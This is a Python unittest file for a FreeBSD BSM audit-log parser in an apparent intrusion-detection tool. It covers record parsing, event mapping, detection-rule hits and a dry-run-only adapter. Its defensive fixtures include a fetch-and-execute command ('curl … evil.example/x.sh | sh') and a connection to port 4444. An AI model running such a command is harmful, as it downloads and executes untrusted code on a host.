# -*- coding: utf-8 -*-
"""adapters/freebsd 的单元测试（标准库 unittest，任何平台都能跑）。

样本使用 FreeBSD ``praudit`` / BSM 风格的**自洽样例**（short header 7 段 +
逐行 token，不经真实 FreeBSD），覆盖：

* FreeBSD 短 header 补齐 → 复用 macOS 解析器的 token 语法；
* execve 聚合（argv/命令行/pid）、open/openat/creat 的 file_create 映射、
  connect 的 socket/端口映射、return/trailer 记录边界、subject token；
* 畸形行/未知 token/游离 token 的容错；
* 时间戳（ctime → UTC）、``act()`` 干跑与 ``dry_run=False`` 拒绝、
  ``verify()`` 结构、离线 collect（文件 / 目录 / stdin）、live 采集的错误路径；
* **与 ``adapters.macos.openbsm`` 的兼容性断言**：同一段 BSM 文本经两个解析器
  得到的 ``event_type`` / 命令行 / 进程 / target 完全一致。

运行：python -m unittest discover -s tests -p "test_*.py"
"""
from __future__ import annotations

import hashlib
import io
import json
import os
import shutil
import sys
import tempfile
import unittest
from unittest import mock

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
if ROOT not in sys.path:
    sys.path.insert(0, ROOT)

import adapters.freebsd as freebsd_pkg
from adapters.freebsd import FreeBSdAdapter
from adapters.freebsd import audit as freebsd_audit
from adapters.macos import openbsm
from core import rules

# ---------------------------------------------------------------- 固定样本
# 说明：以下为 FreeBSD praudit 风格的**自洽样例**（短 header 7 段 + 尾逗号 +
# 逐行 token），不依赖本机 audit(4)/praudit，因此在 Windows CI 上也能验证解析逻辑。
# 真实 FreeBSD 抓取方法见 docs/platforms/freebsd.md 第 5 节。


def header(event='execve(2)', ts='Wed Nov  6 16:00:00 2026', msec='+ 123 msec',
           length=208):
    """构造一行 FreeBSD 短 header（7 段 + 尾逗号）。"""
    return 'header,%d,11,%s,0,%s, %s,' % (length, event, ts, msec)


SAMPLE_EXECVE = [
    header(event='execve(2)', length=208),
    'argument,0,0x00000000,sh',
    'argument,1,0x00000000,-c',
    'argument,2,0x00000000,curl -s http://evil.example/x.sh | sh',
    'path,/bin/sh',
    'attribute,100555,root,wheel,0,0,0,0',
    'subject,-1,root,wheel,root,wheel,1234,1000,0',
    'return,success,0',
    'trailer,208',
]

SAMPLE_OPEN = [
    header(event='open(2)', ts='Wed Nov  6 16:00:05 2026', msec='+ 42 msec',
           length=152),
    'argument,0,0x00000000,0x0202',
    'path,/tmp/aegis-evil.sh',
    'attribute,100644,root,wheel,0,0,0,0',
    'subject,-1,root,wheel,root,wheel,2234,1000,0',
    'return,success,0',
    'trailer,152',
]

SAMPLE_CONNECT = [
    header(event='connect(2)', ts='Wed Nov  6 16:00:10 2026', msec='+ 7 msec',
           length=151),
    'socket-inet,2,4444,203.0.113.7',
    'subject,-1,root,wheel,root,wheel,3234,1000,0',
    'return,success,0',
    'trailer,151',
]

SAMPLE_OPENAT = [
    header(event='openat(2)', ts='Wed Nov  6 16:00:15 2026', msec='+ 8 msec',
           length=160),
    'argument,0,0x00000000,0x0602',
    'path,/var/tmp/aegis-payload',
    'attribute,100644,root,wheel,0,0,0,0',
    'return,success,0',
    'trailer,160',
]

SAMPLE_CREAT = [
    header(event='creat(2)', ts='Wed Nov  6 16:00:20 2026', msec='+ 9 msec',
           length=140),
    'argument,0,0x00000000,0x0601',
    'path,/tmp/aegis-creat',
    'return,success,0',
    'trailer,140',
]

#: 文档 ``docs/platforms/freebsd.md`` 展示的样例（三段记录按顺序拼接）
DOC_SAMPLE_LINES = SAMPLE_EXECVE + SAMPLE_OPEN + SAMPLE_CONNECT
#: 上述样例按 UTF-8、``\\n`` 连接后的 sha256（不含结尾换行）
DOC_SAMPLE_DIGEST = '5b68e83a766c793455b3b44e2168cb58fdda7c4349d3594cc9fc2df4abfa6f56'

# ---------------------------------------------------------------- 兼容性样例
# macOS 侧 17 段 header 形态（subject/return 内联在 header 里）。用来断言
# “同一 BSM 文本经 macos.openbsm 与 freebsd.audit 解析后事件类型/命令行一致”。
LONG_EXECVE = [
    'header,218,11,execve(2),0,Wed Nov  6 16:00:00 2026, + 123 msec, '
    'login,root,root,1234,1000,0,0.0.0.0,text,success,0',
    'argument,0,0x00000000,sh',
    'argument,1,0x00000000,-c',
    'argument,2,0x00000000,curl -s http://evil.example/x.sh | sh',
    'path,/bin/sh',
    'attribute,100555,root,wheel,0,0,0',
    'return,success,0',
    'trailer,218',
]
LONG_OPEN = [
    'header,152,11,open(2),0,Wed Nov  6 16:00:05 2026, + 42 msec, '
    'login,root,root,2234,1000,0,0.0.0.0,text,success,0',
    'argument,0,0x00000000,0x0202',
    'path,/tmp/aegis-evil.sh',
    'attribute,100644,root,wheel,0,0,0',
    'return,success,0',
    'trailer,152',
]
LONG_CONNECT = [
    'header,151,11,connect(2),0,Wed Nov  6 16:00:10 2026, + 7 msec, '
    'login,root,wheel,3234,1000,0,0.0.0.0,text,success,0',
    'socket-inet,2,4444,203.0.113.7',
    'return,success,0',
    'trailer,151',
]
LONG_SAMPLE_LINES = LONG_EXECVE + LONG_OPEN + LONG_CONNECT


# ================================================================ header 归一化
class HeaderNormalizationTest(unittest.TestCase):
    def test_short_header_padded_to_14_fields(self):
        line = 'header,208,11,execve(2),0,Wed Nov  6 16:00:00 2026, + 123 msec,'
        normalized = freebsd_audit.normalize_header_line(line)
        fields = normalized.split(',')
        self.assertEqual(len(fields), 14)
        self.assertEqual(fields[:7], ['header', '208', '11', 'execve(2)', '0',
                                      'Wed Nov  6 16:00:00 2026', ' + 123 msec'])
        self.assertTrue(all(not field for field in fields[7:]))

    def test_short_header_without_trailing_comma(self):
        line = 'header,208,11,execve(2),0,Wed Nov  6 16:00:00 2026, + 123 msec'
        fields = freebsd_audit.normalize_header_line(line).split(',')
        self.assertEqual(len(fields), 14)

    def test_macos_long_header_unchanged(self):
        self.assertEqual(freebsd_audit.normalize_header_line(LONG_EXECVE[0]),
                         LONG_EXECVE[0])

    def test_inline_record_keeps_tokens_after_header(self):
        inline = ','.join(SAMPLE_OPEN)
        normalized = freebsd_audit.normalize_header_line(inline)
        fields = normalized.split(',')
        self.assertTrue(len(fields) > 14)
        self.assertEqual(fields[:7], ['header', '152', '11', 'open(2)', '0',
                                      'Wed Nov  6 16:00:05 2026', ' + 42 msec'])
        self.assertTrue(all(not field for field in fields[7:14]))
        self.assertEqual(fields[14:17], ['argument', '0', '0x00000000'])
        self.assertIn('trailer', fields)

    def test_malformed_header_unchanged(self):
        self.assertEqual(freebsd_audit.normalize_header_line('header,too,few'),
                         'header,too,few')

    def test_non_header_line_unchanged(self):
        self.assertEqual(freebsd_audit.normalize_header_line('path,/bin/sh'),
                         'path,/bin/sh')


# ================================================================ 时间戳
class TimestampTest(unittest.TestCase):
    def test_ctime_to_utc(self):
        event = freebsd_audit.parse_events(SAMPLE_EXECVE)[0]
        self.assertEqual(event.ts, '2026-11-06T16:00:00.123+00:00')

    def test_zero_msec(self):
        lines = [header(msec='+ 0 msec'), 'path,/bin/sh']
        self.assertEqual(freebsd_audit.parse_events(lines)[0].ts,
                         '2026-11-06T16:00:00.000+00:00')

    def test_invalid_timestamp_kept_raw(self):
        lines = [header(ts='not-a-time', msec='+ 0 msec'), 'path,/bin/sh']
        self.assertEqual(freebsd_audit.parse_events(lines)[0].ts, 'not-a-time')

    def test_timestamp_and_socket_helpers_reused(self):
        # 直接复用 macOS 侧的纯函数对象（不是复制实现）
        self.assertIs(freebsd_audit.parse_timestamp, openbsm.parse_timestamp)
        self.assertIs(freebsd_audit.parse_socket, openbsm.parse_socket)
        self.assertIs(freebsd_audit.AuditRecord, openbsm.AuditRecord)
        self.assertEqual(freebsd_audit.PARSER_SOURCE, 'adapters.macos.openbsm')


# ================================================================ 记录解析
class ParseRecordsTest(unittest.TestCase):
    def test_record_boundaries(self):
        records = freebsd_audit.parse_records(SAMPLE_EXECVE + SAMPLE_OPEN)
        self.assertEqual(len(records), 2)
        self.assertEqual(records[0].event, 'execve(2)')
        self.assertEqual(records[1].event, 'open(2)')
        self.assertEqual(records[0].pid, 1234)   # 来自 subject token
        self.assertEqual(records[0].status, 'success')
        self.assertEqual(records[0].retval, '0')
        self.assertEqual([name for name, _ in records[1].tokens],
                         ['argument', 'path', 'attribute', 'subject', 'return',
                          'trailer'])

    def test_trailer_discards_following_tokens(self):
        lines = SAMPLE_OPEN + ['argument,9,0x0,AFTER-TRAILER', 'path,/stray']
        events = freebsd_audit.parse_events(lines)
        self.assertEqual(len(events), 1)
        self.assertEqual(events[0].target['path'], '/tmp/aegis-evil.sh')

    def test_stray_tokens_followed_by_next_header(self):
        lines = SAMPLE_OPEN + ['path,/stray'] + SAMPLE_CONNECT
        events = freebsd_audit.parse_events(lines)
        self.assertEqual([event.event_type for event in events],
                         ['file_create', 'network_connect'])

    def test_orphan_tokens_before_header_skipped(self):
        lines = ['argument,0,0x0,orphan', 'path,/orphan'] + SAMPLE_EXECVE
        events = freebsd_audit.parse_events(lines)
        self.assertEqual(len(events), 1)
        self.assertEqual(events[0].target['path'], '/bin/sh')

    def test_malformed_header_does_not_pollute_previous(self):
        lines = (SAMPLE_EXECVE
                 + ['header,too,few', 'path,/should-not-leak']
                 + SAMPLE_OPEN)
        events = freebsd_audit.parse_events(lines)
        self.assertEqual([event.event_type for event in events],
                         ['process_create', 'file_create'])
        self.assertNotIn('/should-not-leak', events[1].target.get('path', ''))

    def test_unknown_token_ignored(self):
        lines = [header(), 'mystery-token,1,2,3', 'path,/bin/sh']
        events = freebsd_audit.parse_events(lines)
        self.assertEqual(len(events), 1)
        self.assertEqual(events[0].target['path'], '/bin/sh')

    def test_blank_and_comment_lines_skipped(self):
        lines = ['', '   ', '# a comment'] + SAMPLE_EXECVE
        self.assertEqual(len(freebsd_audit.parse_events(lines)), 1)

    def test_missing_trailer_keeps_record(self):
        lines = SAMPLE_EXECVE[:-1]  # 丢掉 trailer
        events = freebsd_audit.parse_events(lines)
        self.assertEqual(len(events), 1)
        self.assertEqual(events[0].event_type, 'process_create')


# ================================================================ execve
class ExecveEventTest(unittest.TestCase):
    def test_execve_maps_process_create_and_argv(self):
        event = freebsd_audit.parse_events(SAMPLE_EXECVE, host='fbsd-1')[0]
        self.assertEqual(event.event_type, 'process_create')
        self.assertEqual(event.os, 'freebsd')
        self.assertEqual(event.host, 'fbsd-1')
        self.assertEqual(event.process.name, 'sh')
        self.assertEqual(event.process.path, '/bin/sh')
        self.assertEqual(event.process.pid, 1234)
        self.assertEqual(event.command_line,
                         "sh -c 'curl -s http://evil.example/x.sh | sh'")
        self.assertEqual(event.target['path'], '/bin/sh')
        self.assertEqual(event.target['mode'], '100555')
        self.assertEqual(event.raw_source, 'bsm:execve(2)')
        self.assertIn('execve(2)', event.raw_id)

    def test_arguments_sorted_by_index(self):
        lines = ([header()]
                 + ['argument,2,0x0,third', 'argument,0,0x0,first',
                    'argument,1,0x0,second', 'path,/bin/sh'])
        event = freebsd_audit.parse_events(lines)[0]
        self.assertEqual(event.command_line, 'first second third')

    def test_argument_text_with_commas_preserved(self):
        lines = ([header()]
                 + ['argument,0,0x0,sh',
                    'argument,1,0x0,http://a.example/x?y=1,z=2',
                    'path,/bin/sh'])
        event = freebsd_audit.parse_events(lines)[0]
        self.assertIn('y=1,z=2', event.command_line)

    def test_missing_path_falls_back_to_argv0(self):
        lines = [header()] + ['argument,0,0x0,sh']
        event = freebsd_audit.parse_events(lines)[0]
        self.assertEqual(event.process.name, 'sh')
        self.assertEqual(event.process.path, '')

    def test_no_arguments_leaves_command_line_empty(self):
        lines = [header(), 'path,/bin/true']
        event = freebsd_audit.parse_events(lines)[0]
        self.assertEqual(event.process.name, 'true')
        self.assertEqual(event.command_line, '')

    def test_subject_supplies_pid_and_sid(self):
        record = freebsd_audit.parse_records(SAMPLE_EXECVE)[0]
        self.assertEqual(record.pid, 1234)
        self.assertEqual(record.sid, 1000)
        self.assertEqual(record.user, 'root')
        self.assertEqual(record.group, 'wheel')

    def test_header_pid_wins_over_subject(self):
        lines = ([LONG_EXECVE[0], 'subject,-1,root,wheel,root,wheel,9999,777,0']
                 + LONG_EXECVE[1:])
        self.assertEqual(freebsd_audit.parse_events(lines)[0].process.pid, 1234)

    def test_parse_subject_with_marker(self):
        info = freebsd_audit.parse_subject('R,-1,root,wheel,root,wheel,4321,99,0')
        self.assertEqual(info['pid'], 4321)
        self.assertEqual(info['sid'], 99)
        self.assertEqual(freebsd_audit.parse_subject('') , {})


# ================================================================ open 家族
class FileEventTest(unittest.TestCase):
    def test_open_with_ocreat_is_file_create(self):
        event = freebsd_audit.parse_events(SAMPLE_OPEN)[0]
        self.assertEqual(event.event_type, 'file_create')
        self.assertEqual(event.target['path'], '/tmp/aegis-evil.sh')
        self.assertEqual(event.target['flags'], '0x202')
        self.assertEqual(event.target['mode'], '100644')
        self.assertEqual(event.target['status'], 'success')
        self.assertEqual(event.target['retval'], '0')
        self.assertEqual(event.process.pid, 2234)

    def test_open_pure_read_is_other(self):
        lines = ([header(event='open(2)'), 'argument,0,0x0,0x0000',
                  'path,/etc/hosts'])
        event = freebsd_audit.parse_events(lines)[0]
        self.assertEqual(event.event_type, 'other')
        self.assertEqual(event.target['path'], '/etc/hosts')

    def test_open_without_flags_is_other(self):
        lines = [header(event='open(2)'), 'path,/etc/passwd']
        self.assertEqual(freebsd_audit.parse_events(lines)[0].event_type, 'other')

    def test_openat_with_ocreat_is_file_create(self):
        event = freebsd_audit.parse_events(SAMPLE_OPENAT)[0]
        self.assertEqual(event.event_type, 'file_create')
        self.assertEqual(event.target['flags'], '0x602')

    def test_creat_with_otrunc_is_file_create(self):
        event = freebsd_audit.parse_events(SAMPLE_CREAT)[0]
        self.assertEqual(event.event_type, 'file_create')
        self.assertEqual(event.target['flags'], '0x601')

    def test_unknown_event_is_other(self):
        lines = [header(event='chmod(2)'), 'path,/tmp/x']
        event = freebsd_audit.parse_events(lines)[0]
        self.assertEqual(event.event_type, 'other')
        self.assertEqual(event.target['path'], '/tmp/x')

    def test_file_event_does_not_fake_process_image(self):
        event = freebsd_audit.parse_events(SAMPLE_OPEN)[0]
        self.assertEqual(event.process.name, '')
        self.assertEqual(event.process.path, '')
        self.assertEqual(event.command_line, '')


# ================================================================ connect
class ConnectEventTest(unittest.TestCase):
    def test_connect_socket_inet(self):
        event = freebsd_audit.parse_events(SAMPLE_CONNECT)[0]
        self.assertEqual(event.event_type, 'network_connect')
        self.assertEqual(event.target['host'], '203.0.113.7')
        self.assertEqual(event.target['port'], 4444)
        self.assertEqual(event.target['family'], 'ipv4')
        self.assertEqual(event.target['saddr'], '2,4444,203.0.113.7')
        self.assertEqual(event.process.pid, 3234)
        self.assertEqual(event.raw_source, 'bsm:connect(2)')

    def test_socket_field_order_tolerated(self):
        lines = [header(event='connect(2)'), 'socket-inet,2,203.0.113.7,4444']
        event = freebsd_audit.parse_events(lines)[0]
        self.assertEqual(event.target['host'], '203.0.113.7')
        self.assertEqual(event.target['port'], 4444)

    def test_connect_ipv6(self):
        lines = [header(event='connect(2)'), 'socket-inet6,30,443,2001:db8::1']
        event = freebsd_audit.parse_events(lines)[0]
        self.assertEqual(event.target['family'], 'ipv6')
        self.assertEqual(event.target['host'], '2001:db8::1')
        self.assertEqual(event.target['port'], 443)

    def test_connect_without_socket_token(self):
        event = freebsd_audit.parse_events([header(event='connect(2)')])[0]
        self.assertEqual(event.event_type, 'network_connect')
        self.assertNotIn('port', event.target)
        self.assertNotIn('host', event.target)

    def test_garbage_socket_tolerated(self):
        lines = [header(event='connect(2)'), 'socket-inet,not,an,address']
        event = freebsd_audit.parse_events(lines)[0]
        self.assertEqual(event.target['family'], 'unknown')
        self.assertNotIn('port', event.target)


# ================================================================ praudit -l 单行
class InlineRecordTest(unittest.TestCase):
    def test_praudit_l_single_line_record(self):
        inline = ','.join(SAMPLE_OPEN)
        events = freebsd_audit.parse_events([inline])
        self.assertEqual(len(events), 1)
        self.assertEqual(events[0].event_type, 'file_create')
        self.assertEqual(events[0].target['path'], '/tmp/aegis-evil.sh')
        self.assertEqual(events[0].target['flags'], '0x202')

    def test_inline_trailer_boundary(self):
        inline = ','.join(SAMPLE_OPEN + ['path,/stray-after-trailer'])
        records = freebsd_audit.parse_records([inline])
        self.assertEqual(len(records), 1)
        # trailer 之后的 token 被丢掉，事件里只保留真正的 path
        self.assertEqual(freebsd_audit.build_event(records[0]).target['path'],
                         '/tmp/aegis-evil.sh')

    def test_header_only_short_line(self):
        events = freebsd_audit.parse_events([header()])
        self.assertEqual(len(events), 1)
        self.assertEqual(events[0].event_type, 'process_create')
        self.assertEqual(events[0].command_line, '')


# ================================================================ 与 macOS 解析器兼容
class ParityWithMacOSParserTest(unittest.TestCase):
    def test_same_bsm_text_same_event_type_and_command_line(self):
        macos_events = openbsm.parse_events(LONG_SAMPLE_LINES, host='h')
        fbsd_events = freebsd_audit.parse_events(LONG_SAMPLE_LINES, host='h')
        self.assertEqual(len(macos_events), 3)
        self.assertEqual(len(fbsd_events), 3)
        self.assertEqual([event.event_type for event in fbsd_events],
                         [event.event_type for event in macos_events])
        self.assertEqual([event.command_line for event in fbsd_events],
                         [event.command_line for event in macos_events])

    def test_same_bsm_text_same_process_and_target(self):
        macos_events = openbsm.parse_events(LONG_SAMPLE_LINES, host='h')
        fbsd_events = freebsd_audit.parse_events(LONG_SAMPLE_LINES, host='h')
        for macos_event, fbsd_event in zip(macos_events, fbsd_events):
            self.assertEqual(fbsd_event.ts, macos_event.ts)
            self.assertEqual(fbsd_event.process, macos_event.process)
            self.assertEqual(fbsd_event.target, macos_event.target)
            self.assertEqual(fbsd_event.raw_id, macos_event.raw_id)

    def test_platform_markers_differ_but_contents_equal(self):
        macos_event = openbsm.parse_events(LONG_EXECVE)[0]
        fbsd_event = freebsd_audit.parse_events(LONG_EXECVE)[0]
        self.assertEqual(macos_event.os, 'macos')
        self.assertEqual(fbsd_event.os, 'freebsd')
        self.assertEqual(macos_event.raw_source, 'openbsm:execve(2)')
        self.assertEqual(fbsd_event.raw_source, 'bsm:execve(2)')

    def test_macos_parser_cannot_parse_freebsd_short_header(self):
        # 差异证据：FreeBSD 短 header 需要 freebsd.audit 先补齐，macOS 解析器独立
        # 喂入时会因 header 段数不足而整体跳过（0 条），FreeBSD 封装能解析 3 条。
        self.assertEqual(openbsm.parse_events(DOC_SAMPLE_LINES), [])
        self.assertEqual(len(freebsd_audit.parse_events(DOC_SAMPLE_LINES)), 3)

    def test_parser_source_constant_points_to_macos_module(self):
        self.assertEqual(freebsd_audit.PARSER_SOURCE, 'adapters.macos.openbsm')


# ================================================================ 规则命中
class RulesHitTest(unittest.TestCase):
    def test_execve_hits_r3(self):
        alerts = rules.evaluate_all(freebsd_audit.parse_events(SAMPLE_EXECVE))
        self.assertIn('R3', [alert.rule for alert in alerts])
        self.assertTrue(all(alert.os == 'freebsd' for alert in alerts))

    def test_connect_4444_hits_r6(self):
        alerts = rules.evaluate_all(freebsd_audit.parse_events(SAMPLE_CONNECT))
        self.assertIn('R6', [alert.rule for alert in alerts])

    def test_connect_443_no_r6(self):
        lines = [header(event='connect(2)'), 'socket-inet,2,443,203.0.113.7']
        self.assertEqual(rules.evaluate_all(freebsd_audit.parse_events(lines)), [])


# ================================================================ 样例 digest
class SampleDigestTest(unittest.TestCase):
    def test_documented_sample_digest_matches(self):
        text = '\n'.join(DOC_SAMPLE_LINES).encode('utf-8')
        digest = hashlib.sha256(text).hexdigest()
        self.assertEqual(digest, DOC_SAMPLE_DIGEST,
                         'docs/platforms/freebsd.md 的样例 digest 与测试样例不一致')


# ================================================================ 适配器
class FreeBSdAdapterTest(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.mkdtemp(prefix='aegis-freebsd-adapter-')

    def tearDown(self):
        shutil.rmtree(self.tmp, ignore_errors=True)

    def _write_sample(self, name='praudit.log'):
        path = os.path.join(self.tmp, name)
        with io.open(path, 'w', encoding='utf-8', newline='\n') as handle:
            handle.write('\n'.join(DOC_SAMPLE_LINES) + '\n')
        return path

    # ---- 元数据 / 离线回放
    def test_metadata(self):
        adapter = FreeBSdAdapter()
        self.assertEqual(adapter.name, 'freebsd')
        self.assertEqual(adapter.tier, 2)
        self.assertIn('/var/audit', adapter.log_path)
        self.assertIn('audit_control', adapter.audit_control)

    def test_collect_replay_text_file(self):
        path = self._write_sample()
        events = FreeBSdAdapter(host='fbsd-test').collect(path)
        self.assertEqual(len(events), 3)
        self.assertEqual([event.event_type for event in events],
                         ['process_create', 'file_create', 'network_connect'])
        self.assertTrue(all(event.os == 'freebsd' for event in events))
        self.assertTrue(all(event.host == 'fbsd-test' for event in events))

    def test_collect_missing_explicit_path(self):
        adapter = FreeBSdAdapter()
        missing = os.path.join(self.tmp, 'nope.log')
        self.assertEqual(adapter.collect(missing), [])
        self.assertIn('不存在', adapter.last_error)

    def test_collect_from_stdin_pipe(self):
        adapter = FreeBSdAdapter(host='fbsd-stdin')
        text = '\n'.join(SAMPLE_EXECVE) + '\n'
        with mock.patch('sys.stdin', io.StringIO(text)):
            events = adapter.collect('-')
        self.assertEqual(len(events), 1)
        self.assertEqual(events[0].event_type, 'process_create')
        self.assertEqual(events[0].host, 'fbsd-stdin')

    def test_collect_directory_sorted_by_name(self):
        first = self._write_sample('20261106160000.not_terminated.host')
        second = self._write_sample('20261106160010.not_terminated.host')
        os.makedirs(os.path.join(self.tmp, 'subdir'))
        events = FreeBSdAdapter(host='h').collect(self.tmp)
        self.assertEqual(len(events), 6)  # 2 个文件 × 3 条记录
        self.assertEqual(events[0].ts, '2026-11-06T16:00:00.123+00:00')
        self.assertEqual(events[-1].event_type, 'network_connect')
        self.assertTrue(os.path.isfile(first) and os.path.isfile(second))

    def test_collect_directory_dedupes_current_symlink(self):
        target = self._write_sample('20261106160000.not_terminated.host')
        link = os.path.join(self.tmp, 'current')
        try:
            os.symlink(target, link)
        except (OSError, NotImplementedError, AttributeError):
            self.skipTest('当前平台不允许普通用户创建符号链接')
        events = FreeBSdAdapter(host='h').collect(self.tmp)
        self.assertEqual(len(events), 3)  # current 与目标实体只读一次

    def test_collect_since_filter(self):
        path = self._write_sample()
        events = FreeBSdAdapter(host='h').collect(
            path, since='2026-11-06T16:00:05+00:00')
        self.assertEqual([event.event_type for event in events],
                         ['file_create', 'network_connect'])

    def test_collect_limit(self):
        path = self._write_sample()
        events = FreeBSdAdapter(host='h').collect(path, limit=2)
        self.assertEqual(len(events), 2)
        self.assertEqual(events[-1].event_type, 'network_connect')

    def test_collect_binary_without_praudit(self):
        path = os.path.join(self.tmp, 'audit.log')
        with open(path, 'wb') as handle:
            handle.write(b'BSM\x00\x00\x00binary')
        adapter = FreeBSdAdapter(log_path=path)
        with mock.patch('adapters.freebsd.adapter.shutil.which', return_value=None):
            self.assertEqual(adapter.collect(path), [])
        self.assertIn('praudit', adapter.last_error)

    # ---- live 采集
    def test_collect_live_non_freebsd(self):
        adapter = FreeBSdAdapter()
        with mock.patch('adapters.freebsd.adapter._is_freebsd', return_value=False):
            self.assertEqual(adapter.collect(), [])
        self.assertIn('非 FreeBSD', adapter.last_error)

    def test_collect_live_freebsd_mocked(self):
        path = self._write_sample()
        adapter = FreeBSdAdapter(log_path=path, host='fbsd-live')
        proc = mock.Mock(returncode=0, stdout='\n'.join(DOC_SAMPLE_LINES) + '\n')
        with mock.patch('adapters.freebsd.adapter._is_freebsd', return_value=True), \
                mock.patch('adapters.freebsd.adapter.shutil.which',
                           return_value='/usr/sbin/praudit'), \
                mock.patch('adapters.freebsd.adapter.subprocess.run',
                           return_value=proc) as runner:
            events = adapter.collect()
        self.assertEqual(len(events), 3)
        self.assertEqual(events[0].host, 'fbsd-live')
        args = runner.call_args[0][0]
        self.assertEqual(args[:2], ['/usr/sbin/praudit', '-l'])
        self.assertEqual(args[2], path)

    def test_collect_live_freebsd_no_log(self):
        adapter = FreeBSdAdapter(
            log_path=os.path.join(self.tmp, 'missing.log'),
            audit_dir=os.path.join(self.tmp, 'missing-dir'))
        with mock.patch('adapters.freebsd.adapter._is_freebsd', return_value=True), \
                mock.patch('adapters.freebsd.adapter.shutil.which',
                           return_value='/usr/sbin/praudit'):
            self.assertEqual(adapter.collect(), [])
        self.assertIn('audit_control', adapter.last_error)

    # ---- act 永远干跑
    def test_act_dry_run_all_actions(self):
        adapter = FreeBSdAdapter()
        for action in ('stop_service', 'quarantine_file', 'block_process', 'whitelist'):
            result = adapter.act(action, {'pid': 1234})
            self.assertTrue(result['dry_run'])
            self.assertEqual(result['commands'], [])
            self.assertEqual(result['tier'], 2)
            self.assertTrue(result['read_only'])
            self.assertIn('Tier 2', result['note'])

    def test_act_never_calls_subprocess(self):
        with mock.patch('adapters.freebsd.adapter.subprocess.run') as runner:
            result = FreeBSdAdapter().act('block_process', {'pid': 1234})
        runner.assert_not_called()
        self.assertTrue(result['dry_run'])

    def test_act_dry_run_false_raises(self):
        adapter = FreeBSdAdapter()
        with self.assertRaises(NotImplementedError):
            adapter.act('block_process', {'pid': 1234}, dry_run=False)
        with self.assertRaises(NotImplementedError):
            adapter.act('any_action', dry_run=False)

    def test_act_result_json_serializable(self):
        result = FreeBSdAdapter().act('whitelist', {'path': '/opt/app/bin/x'})
        json.loads(json.dumps(result, ensure_ascii=False))

    # ---- verify
    def test_verify_structure_on_non_freebsd(self):
        with mock.patch('adapters.freebsd.adapter._is_freebsd', return_value=False):
            info = FreeBSdAdapter().verify()
        for key in ('available', 'source', 'tier', 'note', 'os', 'freebsd',
                    'praudit', 'parser', 'audit_dir', 'log_path', 'log_exists',
                    'audit_control', 'audit_control_exists', 'auto_response'):
            self.assertIn(key, info)
        self.assertIsInstance(info['available'], bool)
        self.assertFalse(info['available'])
        self.assertFalse(info['freebsd'])
        self.assertEqual(info['source'], 'audit(4)')
        self.assertEqual(info['tier'], 2)
        self.assertTrue(info['read_only'])
        self.assertEqual(info['parser'], 'adapters.macos.openbsm')
        self.assertEqual(info['audit_control'], '/etc/security/audit_control')
        self.assertFalse(info['auto_response'])
        self.assertIn('非 FreeBSD', info['note'])

    def test_available_false_on_non_freebsd(self):
        with mock.patch('adapters.freebsd.adapter._is_freebsd', return_value=False):
            adapter = FreeBSdAdapter()
            self.assertFalse(adapter.available())
            self.assertFalse(adapter.verify()['available'])

    def test_verify_mocked_freebsd_available(self):
        with mock.patch('adapters.freebsd.adapter._is_freebsd', return_value=True), \
                mock.patch('adapters.freebsd.adapter.shutil.which',
                           return_value='/usr/sbin/praudit'):
            info = FreeBSdAdapter().verify()
        self.assertTrue(info['available'])
        self.assertTrue(info['freebsd'])
        self.assertIn('FreeBSD', info['note'])

    def test_verify_detects_existing_log_file(self):
        path = self._write_sample()
        with mock.patch('adapters.freebsd.adapter._is_freebsd', return_value=False):
            info = FreeBSdAdapter(log_path=path).verify()
        self.assertTrue(info['log_exists'])
        self.assertEqual(info['log_path'], path)
        self.assertFalse(info['available'])


# ================================================================ 包导出
class PackageExportTest(unittest.TestCase):
    def test_public_exports(self):
        for name in ('FreeBSdAdapter', 'FreeBSDAdapter', 'DEFAULT_AUDIT_DIR',
                     'DEFAULT_AUDIT_LOG', 'DEFAULT_AUDIT_CONTROL', 'PARSER_SOURCE',
                     'AuditRecord', 'build_event', 'normalize_header_line',
                     'parse_events', 'parse_records', 'parse_socket',
                     'parse_subject', 'parse_text', 'parse_timestamp'):
            self.assertTrue(hasattr(freebsd_pkg, name), '缺少导出：%s' % name)

    def test_name_and_tier(self):
        self.assertEqual(freebsd_pkg.FreeBSdAdapter.name, 'freebsd')
        self.assertEqual(freebsd_pkg.FreeBSdAdapter.tier, 2)
        self.assertIs(freebsd_pkg.FreeBSDAdapter, freebsd_pkg.FreeBSdAdapter)


if __name__ == '__main__':
    unittest.main(verbosity=2)
